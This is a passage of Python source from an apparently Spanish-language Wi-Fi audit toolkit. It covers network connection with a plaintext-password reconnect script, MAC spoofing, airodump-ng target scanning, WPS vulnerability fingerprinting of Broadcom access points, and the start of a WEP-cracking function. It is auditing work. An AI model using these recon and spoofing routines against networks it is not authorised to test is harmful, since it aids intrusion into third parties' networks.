    # interfaz original no siga en monitor (con airmon-ng la monitora
    # <base>mon desaparece; si persiste, la restauración es falsa aunque
    # exista otra gestionada con el nombre recortado)
    modo = _modo_interfaz(base)
    modo_orig = modo if interfaz == base else _modo_interfaz(interfaz)
    if modo == "monitor" or modo_orig == "monitor":
        sigue = base if modo == "monitor" else interfaz
        print(f"AVISO: {sigue} sigue en modo monitor: la restauración NO se "
              f"completó; reintenta --accion desactivar o usa wifi-reset")
        return 3
    if modo == "managed":
        print(f"Modo monitor desactivado: {base} vuelve a gestionada y {recon}; "
              f"si aun así no tienes red, reconéctate a mano "
              f"(nmcli device connect {base} o wpa_cli -i {base} reassociate)")
        return 0
    # ni monitor ni gestionada confirmada (iw ausente, interfaz desaparecida
    # o consulta fallida): restauración NO verificada → inconcluyente
    print(f"Modo monitor desactivado, pero no se puede confirmar el modo final "
          f"de {base} (falta 'iw' o la interfaz ha cambiado de nombre): "
          f"{recon} SIN verificar; si no hay red, reconéctate a mano "
          f"(nmcli device connect {base} o wpa_cli -i {base} reassociate)")
    return 3


def _conectar_wpa(ssid, clave, interfaz, espera):
    """Conectar por wpa_supplicant pelado (imágenes sin NetworkManager):
    red temporal con wpa_cli network add + select_network (desconecta las
    demás), esperar COMPLETED con el SSID y empujar DHCP. No persiste tras
    reinicio (no se toca netplan/NM): el guion .sh grabado es la vía de
    reconexión. Mismos códigos que wifi_connect: 0 conectado, 1 no, 3 sin
    respuesta."""
    wpa_cli = shutil.which("wpa_cli")
    if not wpa_cli:
        raise ValueError("falta 'nmcli' (paquete network-manager) y tampoco "
                         "'wpa_cli' (paquete wpasupplicant)")
    # sintaxis clásica (add_network/set_network/select_network): el
    # subcomando «network add» es moderno y los wpa_cli viejos (las placas
    # del banco) responden «Unknown command 'network'»
    try:
        alta = subprocess.run([wpa_cli, "-i", interfaz, "add_network"],
                              capture_output=True, text=True, timeout=15,
                              check=False)
    except subprocess.TimeoutExpired:
        _evento(f"wifi-conectar {ssid!r}: wpa_cli sin respuesta")
        print("wpa_supplicant no responde por el socket de "
              f"{interfaz}; prueba el guion grabado o wifi-reset")
        return 3
    if alta.returncode != 0 or not (alta.stdout or "").strip().isdigit():
        detalle = (alta.stderr or alta.stdout or "").strip().splitlines()
        _evento(f"wifi-conectar {ssid!r}: wpa_cli add_network "
                f"rc={alta.returncode} "
                f"{(detalle[0] if detalle else 'sin detalle')[:80]}")
        print("wpa_cli rechazó la red: "
              + (detalle[0] if detalle else "sin detalle")
              + f" (¿hay wpa_supplicant activo en {interfaz}?)")
        return 1
    red = (alta.stdout or "").strip()
    for campo, valor in (("ssid", f'"{ssid}"'), ("psk", f'"{clave}"'),
                         ("key_mgmt", "WPA-PSK")):
        subprocess.run([wpa_cli, "-i", interfaz, "set_network", red, campo,
                        valor], capture_output=True, timeout=15, check=False)
    subprocess.run([wpa_cli, "-i", interfaz, "reconfigure"],
                   capture_output=True, timeout=15, check=False)
    r = subprocess.run([wpa_cli, "-i", interfaz, "select_network", red],
                       capture_output=True, text=True, timeout=15,
                       check=False)
    _evento(f"wifi-conectar {ssid!r}: wpa_cli red {red} select_network "
            f"rc={r.returncode} salida={(r.stdout or '').strip()[:40]!r}")
    fin = time.time() + int(espera)
    while time.time() < fin:
        time.sleep(2)
        est = subprocess.run([wpa_cli, "-i", interfaz, "status"],
                             capture_output=True, text=True, timeout=15,
                             check=False)
        campos = dict(l.split("=", 1) for l in (est.stdout or "").splitlines()
                      if "=" in l)
        if campos.get("wpa_state") == "COMPLETED" and \
                campos.get("ssid", "").strip('"') == ssid:
            _empujar_dhcp(interfaz)
            _evento(f"wifi-conectar {ssid!r}: OK por wpa_supplicant "
                    f"(red {red})")
            print(f"conectado a «{ssid}» por {interfaz} (wpa_supplicant, "
                  f"red temporal {red}; no persiste tras reinicio — usa el "
                  "guion grabado o wifi-conectar de nuevo)")
            return 0
    _evento(f"wifi-conectar {ssid!r}: sin COMPLETED tras {int(espera)} s")
    print(f"no conectado a «{ssid}» tras {int(espera)} s "
          "(revisa contraseña, señal o si la red es WPA2-PSK)")
    return 1


def wifi_connect(ssid, clave, interfaz=None, script=None, espera=25,
                 seco=False):
    """Conecta a una red WiFi por NetworkManager y graba un guion .sh (modo
    700, contraseña en claro) para reconectar a mano. El guion se escribe
    ANTES de conectar: si la sesión SSH cae al cambiar de red, el guion ya
    está en disco y la reconexión es tan fácil como ejecutarlo (o dejar que
    NetworkManager reconecte solo: el perfil queda guardado).
    """
    if not ssid:
        raise ValueError("falta --ssid")
    if not 5 <= int(espera) <= 300:
        raise ValueError("--espera debe estar entre 5 y 300 segundos")
    if interfaz and not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if not interfaz:
        disponibles = _interfaces_wifi()
        if not disponibles:
            if not seco:
                raise ValueError("no hay ninguna interfaz WiFi en /sys/class/net")
            interfaz = "(la WiFi por defecto)"
        else:
            predeterminada = _interfaz_predeterminada()
            interfaz = (predeterminada if predeterminada in disponibles
                        else disponibles[0])
    if interfaz != "(la WiFi por defecto)" and \
            _modo_interfaz(interfaz) == "monitor":
        raise ValueError(f"'{interfaz}' está en modo monitor; primero "
                         "wifi-monitor --accion desactivar")
    destino = Path(script) if script else Path.home() / (
        "wifi-" + re.sub(r"[^A-Za-z0-9._-]", "_", ssid) + ".sh")
    if seco:
        print(f"Plan: conectar {interfaz} a «{ssid}» por nmcli (o "
              f"wpa_cli si no hay NetworkManager) y grabar el "
              f"guion de reconexión en {destino}")
        return 0
    nmcli = shutil.which("nmcli")
    if not nmcli and not shutil.which("wpa_cli"):
        raise ValueError("falta nmcli (paquete network-manager) y tampoco "
                         "existe wpa_cli (paquete wpasupplicant)")
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    if clave is None:
        if not sys.stdin.isatty():
            raise ValueError("falta --pass (o lánzalo en una terminal para "
                             "escribirla sin eco)")
        clave = getpass.getpass("Contraseña WiFi: ")
        if not clave:
            raise ValueError("la contraseña no puede estar vacía")
    # 1) el guion va primero: si cambiar de red tumba esta sesión, ya queda
    #    grabado (contraseña en claro: modo 700 y propiedad del usuario)
    guion = (
        "#!/usr/bin/env bash\n"
        f"# Reconectar a «{ssid}» por {interfaz} — generado por "
        "kit-auditoria-claves\n"
        "# Contiene la contraseña en claro: mantén el modo 700.\n"
        "set -u\n"
        f"IFACE={shlex.quote(interfaz)}; SSID={shlex.quote(ssid)}; "
        f"PASS={shlex.quote(clave)}\n"
        "if nmcli=$(command -v nmcli); then\n"
        "  nmcli device wifi connect \"$SSID\" password \"$PASS\" "
        "ifname \"$IFACE\" || true\n"
        "elif wpa_cli=$(command -v wpa_cli); then\n"
        "  Q='\"'\n"
        "  red=$($wpa_cli -i \"$IFACE\" add_network) || true\n"
        "  case \"$red\" in (*[!0-9]*|'') red=;; esac\n"
        "  [ -n \"$red\" ] || { echo 'falta wpa_supplicant activo en ' "
        "\"$IFACE\" >&2; exit 2; }\n"
        "  $wpa_cli -i \"$IFACE\" set_network \"$red\" ssid \"$Q$SSID$Q\"\n"
        "  $wpa_cli -i \"$IFACE\" set_network \"$red\" psk \"$Q$PASS$Q\"\n"
        "  $wpa_cli -i \"$IFACE\" set_network \"$red\" key_mgmt WPA-PSK\n"
        "  $wpa_cli -i \"$IFACE\" reconfigure\n"
        "  $wpa_cli -i \"$IFACE\" select_network \"$red\"\n"
        "else\n"
        "  echo 'falta nmcli y wpa_cli' >&2; exit 2\n"
        "fi\n"
        f"for i in $(seq 1 {int(espera)}); do\n"
        "  if [ -n \"${nmcli:-}\" ]; then\n"
        "    perfil=$(nmcli -t -f GENERAL.CONNECTION dev show "
        "\"$IFACE\" 2>/dev/null | cut -d: -f2-)\n"
        "    case \"$perfil\" in\n"
        "      \"$SSID\"*|*\"$SSID\"*)\n"
        "        echo \"conectado a $SSID por $IFACE\"; exit 0;;\n"
        "    esac\n"
        "  else\n"
        "    $wpa_cli -i \"$IFACE\" status 2>/dev/null | "
        "grep -q \"^ssid=$SSID\\$\" && \\\n"
        "      $wpa_cli -i \"$IFACE\" status | grep -q "
        "\"^wpa_state=COMPLETED$\" && \\\n"
        "      { echo \"conectado a $SSID por $IFACE\"; exit 0; }\n"
        "  fi\n"
        "  sleep 1\n"
        "done\n"
        f"echo \"no conectado a $SSID tras {int(espera)} s\" >&2\n"
        "exit 1\n"
    )
    destino.write_text(guion)
    os.chmod(destino, 0o700)
    usuario = os.environ.get("SUDO_USER")
    if os.geteuid() == 0 and usuario:
        try:
            pw = pwd.getpwnam(usuario)
            os.chown(destino, pw.pw_uid, pw.pw_gid)
        except KeyError:
            pass
    # 2) conectar
    if interfaz == _interfaz_predeterminada():
        print("[!] tu sesión probablemente vive por esta interfaz: al "
              "conectar a la red nueva SSH caerá si cambia la IP; "
              "reconéctate al volver — el guion ya está grabado en "
              f"{destino}")
    _evento(f"wifi-conectar ssid={ssid!r} por {interfaz} (guion {destino})")
    if not nmcli:
        # imagen ligera sin NetworkManager: wpa_supplicant pelado
        return _conectar_wpa(ssid, clave, interfaz, espera)
    try:
        proceso = subprocess.run(
            [nmcli, "device", "wifi", "connect", ssid, "password", clave,
             "ifname", interfaz],
            capture_output=True, text=True, timeout=int(espera) + 20,
            check=False)
    except subprocess.TimeoutExpired:
        _evento(f"wifi-conectar {ssid!r}: nmcli sin respuesta "
                f"({int(espera) + 20} s)")
        print(f"nmcli no respondió en {int(espera) + 20} s; prueba el guion "
              f"{destino} o wifi-reset")
        return 3
    if proceso.returncode != 0:
        detalle = (proceso.stderr or proceso.stdout).strip().splitlines()
        _evento(f"wifi-conectar {ssid!r}: nmcli rc={proceso.returncode} "
                f"{(detalle[0] if detalle else 'sin detalle')[:80]}")
        print("nmcli rechazó la conexión: "
              + (detalle[0] if detalle else "sin detalle"))
        print(f"el guion queda igualmente en {destino}")
        return 1
    # 3) verificar: el perfil activo de la interfaz debe ser de esa red
    perfil = ""
    try:
        dev = subprocess.run(
            [nmcli, "-t", "-f", "GENERAL.CONNECTION", "device", "show",
             interfaz], capture_output=True, text=True, timeout=15,
            check=False).stdout
        perfil = dev.split(":", 1)[-1].strip() if ":" in dev else ""
    except subprocess.TimeoutExpired:
        pass
    if perfil and perfil != "--" and (perfil.startswith(ssid)
                                      or ssid in perfil):
        _evento(f"wifi-conectar {ssid!r}: OK (perfil {perfil!r} por {interfaz})")
        print(f"conectado a «{ssid}» por {interfaz}; "
              f"guion de reconexión: {destino}")
        return 0
    _evento(f"wifi-conectar {ssid!r}: nmcli aceptó pero perfil activo "
            f"{perfil!r} != {ssid!r}")
    print(f"nmcli aceptó pero el perfil activo de {interfaz} es "
          f"«{perfil or 'ninguno'}», no «{ssid}»; revisa la señal o ejecuta "
          f"{destino}")
    return 1


def wifi_reset(interfaz=None, con_driver=False, seco=False):
    """Reinicia el estado de la interfaz WiFi: link down/up + reconexión de
    NetworkManager y, con --con-driver, rebind completo del driver PCI (el
    «apagar y encender» para tarjetas mt7925 colgadas que no responden a
    un simple down/up). No toca el modo monitor: si la interfaz está en
    monitor, desactívalo antes con wifi-monitor --accion desactivar.
    """
    if interfaz and not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if not interfaz:
        disponibles = _interfaces_wifi()
        if not disponibles:
            raise ValueError("no hay ninguna interfaz WiFi en /sys/class/net")
        predeterminada = _interfaz_predeterminada()
        interfaz = (predeterminada if predeterminada in disponibles
                    else disponibles[0])
    if _modo_interfaz(interfaz) == "monitor":
        raise ValueError(f"'{interfaz}' está en modo monitor; primero "
                         "wifi-monitor --accion desactivar")
    if seco:
        print(f"Plan: reiniciar {interfaz} (ip link down/up + reconexión "
              f"NetworkManager)"
              + (" + rebind del driver PCI" if con_driver else ""))
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    ip = shutil.which("ip")
    if not ip:
        raise ValueError("falta la utilidad ip (iproute2)")
    driver = None
    dispositivo = None
    nombre_fisico = ""
    if con_driver:
        dispositivo = Path(f"/sys/class/net/{interfaz}/device")
        if not dispositivo.is_dir():
            raise ValueError(f"{interfaz} no es un dispositivo físico "
                             "(¿interfaz virtual?)")
        enlace = dispositivo / "driver"
        if not enlace.is_dir():
            raise ValueError(f"{interfaz} no tiene driver PCI asociado")
        driver = enlace.resolve()
        nombre_fisico = dispositivo.resolve().name
    if driver:
        (driver / "unbind").write_text(nombre_fisico)
        time.sleep(2)
        (driver / "bind").write_text(nombre_fisico)
        for _ in range(15):
            if Path(f"/sys/class/net/{interfaz}").is_dir():
                break
            time.sleep(1)
        else:
            print(f"AVISO: el rebind del driver no devolvió {interfaz} en "
                  "15 s; puede que el kernel la regenere con otro nombre "
                  "(mira --listar)")
            return 1
    subprocess.run([ip, "link", "set", interfaz, "down"], check=False,
                   capture_output=True, timeout=15)
    time.sleep(2)
    subprocess.run([ip, "link", "set", interfaz, "up"], check=False,
                   capture_output=True, timeout=15)
    nmcli = shutil.which("nmcli")
    if nmcli:
        nm = subprocess.run(["systemctl", "is-active", "NetworkManager"],
                            capture_output=True, text=True, timeout=10,
                            check=False)
        if nm.stdout.strip() != "active":
            subprocess.run(["systemctl", "start", "NetworkManager"],
                           capture_output=True, timeout=30, check=False)
            time.sleep(2)
        subprocess.run([nmcli, "device", "connect", interfaz],
                       capture_output=True, timeout=20, check=False)
    estado = ""
    ruta_estado = Path(f"/sys/class/net/{interfaz}/operstate")
    if ruta_estado.is_file():
        estado = ruta_estado.read_text().strip()
    print(f"{interfaz} reiniciada (estado del link: {estado or 'desconocido'})")
    if nmcli:
        info = subprocess.run([nmcli, "-t", "-f", "GENERAL.STATE,GENERAL"
                               "-CONNECTIONS.AVAILABLE-CONNECTION-PATH",
                               "device", "show", interfaz],
                              capture_output=True, text=True, timeout=10,
                              check=False)
        for linea in info.stdout.splitlines():
            if "AVAILABLE-CONNECTION-PATH" in linea and linea.split(":")[-1]:
                print("reconectando a los perfiles guardados de la interfaz")
                break
    if estado in ("up", "lowerlayerdown"):
        return 0
    return 1


MAC_RE = re.compile(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}\Z")


def wifi_mac(interfaz=None, mac=None, restaurar=False, seco=False):
    """Cambia la MAC de la interfaz WiFi (spoof para privacidad o para
    pruebas) o la restaura a la de fábrica (--restaurar, vía ethtool -P).
    Con --mac random genera una localmente administrada (bit 0x02).
    """
    if interfaz and not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if not interfaz:
        disponibles = _interfaces_wifi()
        if not disponibles:
            raise ValueError("no hay ninguna interfaz WiFi en /sys/class/net")
        predeterminada = _interfaz_predeterminada()
        interfaz = (predeterminada if predeterminada in disponibles
                    else disponibles[0])
    if _modo_interfaz(interfaz) == "monitor":
        raise ValueError(f"'{interfaz}' está en modo monitor; primero "
                         "wifi-monitor --accion desactivar")
    if restaurar:
        objetivo = "la permanente de fábrica (ethtool -P)"
    elif mac in (None, "", "random"):
        semilla = bytearray(secrets.token_bytes(6))
        semilla[0] = (semilla[0] & 0xFC) | 0x02
        objetivo = ":".join(f"{b:02x}" for b in semilla)
    elif MAC_RE.match(mac):
        objetivo = mac.lower()
    else:
        raise ValueError("--mac debe ser AA:BB:CC:DD:EE:FF, 'random' o "
                         "usar --restaurar")
    if seco:
        print(f"Plan: fijar MAC de {interfaz} a {objetivo} "
              "(NM suelto si existe + link down + ip link set address + up + "
              "reconexión NM o wpa_cli)")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    if restaurar:
        objetivo = ""
        ethtool = shutil.which("ethtool")
        if ethtool:
            salida = subprocess.run([ethtool, "-P", interfaz],
                                    capture_output=True, text=True,
                                    timeout=10, check=False)
            objetivo = (salida.stdout.split(":")[-1].strip().lower()
                        if salida.returncode == 0 else "")
        if not MAC_RE.match(objetivo or ""):
            # plan B: ip link ya imprime «permaddr» cuando el driver lo
            # expone (ethtool puede no estar instalado)
            salida = subprocess.run([shutil.which("ip") or "ip",
                                     "link", "show", interfaz],
                                    capture_output=True, text=True,
                                    timeout=10, check=False)
            desde = re.search(r"permaddr\s+([0-9a-f:]{17})", salida.stdout)
            objetivo = desde.group(1) if desde else ""
        if not MAC_RE.match(objetivo or ""):
            raise ValueError("ni ethtool -P ni «permaddr» de ip link "
                             "devolvieron la MAC permanente (¿interfaz "
                             "virtual? prueba --mac explícita)")
    ip = shutil.which("ip")
    nmcli = shutil.which("nmcli")
    actual = Path(f"/sys/class/net/{interfaz}/address").read_text().strip()
    _evento(f"wifi-mac {interfaz}: {actual} → {objetivo}")
    # radios con firmware notoriamente frágil al cambio de MAC en runtime
    # (XR819 de la Orange Pi Zero: el enlace muere hasta nuevo arranque,
    # con o sin supplicant, por down/up y con la unidad parada). Avisar
    # antes, no prometer reconexión imposible.
    try:
        driver = Path(f"/sys/class/net/{interfaz}/device/driver").resolve().name
    except OSError:
        driver = ""
    if driver == "xradio_wlan":
        _evento(f"wifi-mac {interfaz}: driver xradio_wlan (XR819) — cambio "
                "de MAC conocido por tumbar la radio hasta reinicio")
        print("[!] driver xradio_wlan (XR819): en el banco de pruebas TODOS "
              "los cambios de MAC en runtime aislaron la placa hasta "
              "reinicio físico, con supplicant vivo, parado o interfaz "
              "down. El kit intentará reconectar y el diario dejará fe, "
              "pero da por hecho que hará falta un reinicio (la MAC "
              "original vuelve sola al arrancar).")
    with open(os.devnull, "wb") as nada:
        if nmcli:
            subprocess.run([nmcli, "device", "set", interfaz, "managed",
                            "off"], stdout=nada, stderr=nada, timeout=15,
                           check=False)
            time.sleep(2)  # NM debe soltar el nl80211 antes del down
        wpa = shutil.which("wpa_cli")
        if wpa:
            # cambiar la MAC con la asociación viva revienta el firmware de
            # ciertas radios (XR819 de la Orange Pi Zero: la placa queda
            # aislada hasta reinicio físico): desconectar y deshabilitar el
            # supplicant ORDENADAMENTE antes de tocar la MAC
            for orden in ("disconnect", "disable"):
                subprocess.run([wpa, "-i", interfaz, orden], stdout=nada,
                               stderr=nada, timeout=15, check=False)
            _evento(f"wifi-mac {interfaz}: supplicant desconectado y "
                    "deshabilitado antes del cambio")
        # última hipótesis en radios que entran en pánico con el cambio de
        # MAC (XR819): hacerlo con el supplicant PARADO, radio totalmente
        # ociosa; la cadena de reconexión reará la unidad después
        systemctl = shutil.which("systemctl")
        if systemctl:
            for unidad in _unidades_supplicant(interfaz):
                subprocess.run([systemctl, "stop", unidad], stdout=nada,
                               stderr=nada, timeout=30, check=False)
                _evento(f"wifi-mac {interfaz}: detenido {unidad} antes del "
                        "cambio (radio ociosa)")
        subprocess.run([ip, "link", "set", interfaz, "down"], stdout=nada,
                       stderr=nada, timeout=15, check=False)
        cambio = subprocess.run([ip, "link", "set", interfaz, "address",
                                 objetivo], stdout=nada, stderr=nada,
                                timeout=15, check=False)
        subprocess.run([ip, "link", "set", interfaz, "up"], stdout=nada,
                       stderr=nada, timeout=15, check=False)
        if nmcli:
            subprocess.run([nmcli, "device", "set", interfaz, "managed",
                            "on"], stdout=nada, stderr=nada, timeout=15,
                           check=False)
            subprocess.run([nmcli, "device", "connect", interfaz],
                           stdout=nada, stderr=nada, timeout=20, check=False)
            recon = "NM reconecta con los perfiles guardados"
        elif _reconectar_wpa(interfaz):
            recon = ("wpa_supplicant reasociado con las redes guardadas "
                     "(sin 'nmcli'); si no vuelve la IP, fuerza DHCP: "
                     f"dhcpcd -n {interfaz} o dhclient -1 {interfaz}")
        else:
            recon = ("sin 'nmcli' ni 'wpa_cli' la red NO se reconectará "
                     f"sola: wpa_cli -i {interfaz} reassociate a mano")
    if cambio.returncode != 0:
        raise ValueError(f"ip link set address falló (¿MAC rechazada por el "
                         f"driver?) para {objetivo}")
    print(f"MAC de {interfaz}: {actual} → {objetivo}")
    print(f"{recon}; si la red filtra por MAC (Filtrado MAC del router), el "
          "cambio cortará la conexión hasta que la añadas a la lista o "
          "restaures con --restaurar")
    return 0


def _ap_del_csv(csv_path):
    """APs del CSV de airodump: [(bssid, canal, essid, potencia)], sin duplicados."""
    from wifi_capture_utils import normalizar_mac
    vistos = {}
    with Path(csv_path).open(newline="", encoding="utf-8", errors="replace") as archivo:
        import csv as _csv
        for fila in _csv.reader(archivo):
            if not fila:
                continue
            primero = fila[0].strip()
            if primero == "Station MAC":
                break
            if primero == "BSSID" or len(fila) < 14:
                continue
            try:
                mac = normalizar_mac(primero)
                canal = int(fila[3].strip())
                potencia = int(fila[8].strip())
            except ValueError:
                continue
            if not 1 <= canal <= 233:
                continue
            nombre = fila[13].strip() or "(oculta)"
            if mac not in vistos or potencia > vistos[mac][3]:
                vistos[mac] = (mac, canal, nombre, potencia)
    return sorted(vistos.values(), key=lambda ap: -ap[3])


def _dir_listas():
    # espejo python de mon_diferido_dir(): donde viven los logs de escaneo
    # legibles por la opción «usar la última lista guardada»
    base = os.environ.get("AUDITORIA_DIR") or os.environ.get("AUDITOR_LOGS")
    if base:
        return Path(base) / "monitor_diferido"
    if os.geteuid() == 0 and os.environ.get("SUDO_USER"):
        try:
            return (Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir)
                    / "auditoria_logs" / "monitor_diferido")
        except KeyError:
            pass
    return Path.home() / "auditoria_logs" / "monitor_diferido"


def wifi_escanear(interfaz, banda="abg", segundos=20, forzar=False, seco=False,
                  guardar_en=None):
    """Escanea el entorno y lista objetivos numerados para elegir uno.

    Si la interfaz no está en modo monitor la activa (con --forzar si es la
    de tu ruta por defecto) y DEJA el modo monitor activo al terminar: sólo
    wifi-monitor --accion desactivar lo quita. Imprime una línea
    `MONITOR <interfaz>` y luego `AP <n> <BSSID> <canal> <potencia> <ESSID>`
    por cada red vista, en orden de señal.

    La lista se vuelca a disco desde el segundo 0, al ver cada AP nuevo
    (≈1 s de pérdida máxima) y como tarde cada 10 s, y también al recibir
    Ctrl+C/SIGTERM/SIGHUP (se interrumpe el escaneo y se guarda lo visto
    hasta ese momento): si tu máquina se reinicia o tu SSH cae a mitad del
    escaneo —típico en la Orange Pi Zero—, la lista parcial queda en un
    `wifi-escanear_parcial_*.log` (en disco: sobrevive al reinicio)
    reelegible con la opción 3. Con --guardar-en se fija la ruta del vuelco
    (el menú del auditor la usa para que el log final y el parcial sean el
    mismo fichero).
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if not 5 <= segundos <= 1200:
        raise ValueError("segundos fuera de 5..1200")
    if banda not in ("bg", "a", "abg"):
        raise ValueError("banda debe ser bg, a o abg")
    if seco:
        print(f"Plan: escanear con {interfaz} (banda {banda}, {segundos}s); "
              "activar monitor si hace falta y dejarlo activo; vuelco "
              "parcial cada 10 s y al interrumpir")
        return 0
    if _modo_interfaz(interfaz) == "monitor":
        monitor = interfaz
    else:
        if interfaz not in _interfaces_wifi():
            raise ValueError(f"'{interfaz}' no es una interfaz WiFi; usa --listar")
        monitor = activar_monitor(interfaz, forzar)
    airodump = shutil.which("airodump-ng")
    if not airodump:
        raise ValueError("falta airodump-ng (paquete aircrack-ng)")
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    limitar_captura()
    _evento(f"wifi-escanear inicio: monitor={monitor} banda={banda} {segundos}s")
    if guardar_en:
        parcial = Path(guardar_en)
    else:
        parcial = _dir_listas() / f"wifi-escanear_parcial_{int(time.time())}.log"
    estado: dict = {"parar": False, "transcurrido": 0, "tmp": "",
                    "aps": -1, "ultimo": 0.0}

    def _interrumpir(_senal, _marco):
        estado["parar"] = True
        try:
            _vuelca(fuerza=True)
        except Exception:
            pass

    for senal in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(senal, _interrumpir)
        except (ValueError, OSError):
            pass

    def _vuelca(fuerza=False):
        # lista parcial al disco: sobrevive a caídas y reinicios (lo que hay
        # en el CSV de airodump es lo que se ha visto hasta ahora). Se escribe
        # al cambiar el número de APs vistos y como mucho cada 10 s
        if estado["tmp"] == "":
            return
        try:
            csvs = sorted(Path(estado["tmp"]).glob("scan-*.csv"))
            aps = _ap_del_csv(csvs[-1]) if csvs else []
            ahora = time.time()
            if (not fuerza and len(aps) == estado["aps"]
                    and ahora - estado["ultimo"] < 10):
                return
            estado["aps"] = len(aps)
            estado["ultimo"] = ahora
            parcial.parent.mkdir(parents=True, exist_ok=True)
            with open(parcial, "w", encoding="utf-8") as fh:
                fh.write(f"MONITOR {monitor}\n")
                for n, (mac, canal, nombre, potencia) in enumerate(aps, 1):
                    fh.write(f"AP {n} {mac} {canal} {potencia} {nombre}\n")
                fh.flush()
                os.fsync(fh.fileno())
        except OSError:
            pass

    with tempfile.TemporaryDirectory(prefix="kit-escaneo-") as tmp:
        estado["tmp"] = tmp
        proceso = subprocess.Popen(
            [airodump, "--band", banda, "--output-format", "csv",
             "--write-interval", "1", "-w", Path(tmp) / "scan", monitor],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            _vuelca(fuerza=True)  # el fichero existe desde el segundo 0
            while estado["transcurrido"] < segundos and not estado["parar"]:
                paso = min(10, segundos - estado["transcurrido"])
                for _ in range(paso):
                    if estado["parar"]:
                        break
                    subprocess.run(["sleep", "1"], check=False)
                    estado["transcurrido"] += 1
                    _vuelca()
            proceso.terminate()
            proceso.wait(timeout=15)
        finally:
            if proceso.poll() is None:
                proceso.kill()
        if estado["parar"]:
            print(f"[i] escaneo interrumpido a los {estado['transcurrido']} s; "
                  f"lista parcial en {parcial}")
            _evento(f"wifi-escanear INTERRUMPIDO a los {estado['transcurrido']} s; "
                    f"parcial en {parcial}")
        csvs = sorted(Path(tmp).glob("scan-*.csv"))
        if not csvs:
            if estado["parar"]:
                print("el escaneo se interrumpió antes de ver ninguna red; "
                      f"nada que guardar en {parcial}")
                return 1
            _evento("wifi-escanear no creó CSV (¿interfaz monitor?)")
            raise ValueError("el escaneo no creó CSV; comprueba la interfaz monitor")
        aps = _ap_del_csv(csvs[-1])
        # vuelco final con el CSV ya releído: si hubo interrupción, el del
        # handler pudo escribirse antes de que el CSV existiera
        _vuelca(fuerza=True)
    print(f"MONITOR {monitor}")
    _evento(f"wifi-escanear fin: {len(aps)} APs en {parcial}")
    if not aps:
        print("No se vio ninguna red; prueba otra banda o más segundos")
        return 1
    for numero, (mac, canal, nombre, potencia) in enumerate(aps, 1):
        print(f"AP {numero} {mac} {canal} {potencia} {nombre}")
    return 0


def wifi_wpsplinter(interfaz, ssid, salida=None, seco=False):
    """Huella activa WPSplinter (desbordamiento WPS en monitor Broadcom).

    Lanza el fingerprinter de Quentin Kaiser (third_party/broadcom-wps, MIT)
    contra un SSID: envía EAP fragmentados y clasifica el reensamblador del
    AP como LIKELY_VULNERABLE / LIKELY_NOT_VULNERABLE / INCONCLUSIVE. No
    explota nada ni tumba el AP; es una prueba pasiva-activa acotada.
    Requiere root, la interfaz en modo monitor y la librería scapy.
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if not ssid or len(ssid.encode("utf-8")) > 32:
        raise ValueError("SSID de 1 a 32 bytes")
    script = Path(__file__).resolve().parent / "third_party" / "broadcom-wps" / "broadcom_fingerprint.py"
    if not script.is_file():
        raise ValueError(f"falta {script}")
    if seco:
        print(f"Plan: fingerprinter WPSplinter sobre '{ssid}' con {interfaz} "
              f"(requiere root, monitor y scapy)")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    if _modo_interfaz(interfaz) != "monitor":
        raise ValueError(f"{interfaz} no está en modo monitor; usa wifi-monitor "
                         "--accion activar o la opción 'Escaneo de objetivos'")
    try:
        import scapy  # noqa: F401
    except ImportError:
        raise ValueError("falta la librería scapy (python3 -m pip install --user "
                         "--break-system-packages scapy)")
    if salida:
        destino = Path(salida).expanduser()
    else:
        inicio = Path.home()
        usuario = os.environ.get("SUDO_USER")
        if usuario and os.geteuid() == 0:
            try:
                inicio = Path(pwd.getpwnam(usuario).pw_dir)
            except KeyError:
                pass
        destino = inicio / "capturas_wifi" / "wpsplinter"
    destino.mkdir(parents=True, exist_ok=True, mode=0o700)
    print(f"Evidencias (pcap + JSON) en: {destino}")
    try:
        subprocess.run(["iw", "dev", interfaz, "info"], capture_output=True,
                       timeout=5, check=True)
    except (OSError, subprocess.TimeoutExpired, subprocess.CalledProcessError):
        pass
    rc = subprocess.run([sys.executable, str(script), "--interface", interfaz,
                         "--ssid", ssid], cwd=destino, check=False).returncode
    usuario = os.environ.get("SUDO_USER")
    if usuario and os.geteuid() == 0:
        subprocess.run(["chown", "-R", usuario, str(destino)], capture_output=True,
                       timeout=15, check=False)
    if rc == 0:
        print("Veredicto concluyente: revisa result.json y el informe anterior.")
    elif rc == 1:
        print("Veredicto INCONCLUSIVE: el AP no respondió de forma clara; "
              "prueba con más duración o comprueba que anuncia WPS.")
    else:
        print("El fingerprinter terminó con error (2): revisa SSID exacto e interfaz.")
    return rc



def _carpeta_capturas(prefijo, salida=None):
    if salida or os.environ.get("AUDITOR_CAPTURAS_DIR"):
        base = Path(salida or os.environ["AUDITOR_CAPTURAS_DIR"])
    elif os.environ.get("SUDO_USER"):
        base = Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir) / "capturas_wifi"
    else:
        base = Path.home() / "capturas_wifi"
    if base.is_symlink():
        raise ValueError("la salida no puede ser un enlace simbólico")
    base.mkdir(parents=True, exist_ok=True)
    return Path(tempfile.mkdtemp(prefix=prefijo, dir=base))


def _ceder(carpeta):
    if os.environ.get("SUDO_UID") and os.environ.get("SUDO_GID"):
        uid, gid = int(os.environ["SUDO_UID"]), int(os.environ["SUDO_GID"])
        for ruta in carpeta.rglob("*"):
            os.chown(ruta, uid, gid)
        os.chown(carpeta, uid, gid)


def wep(interfaz, bssid, canal, segundos=90, seco=False):
    """Captura IVs con airodump y prueba el crackeo WEP con aircrack."""
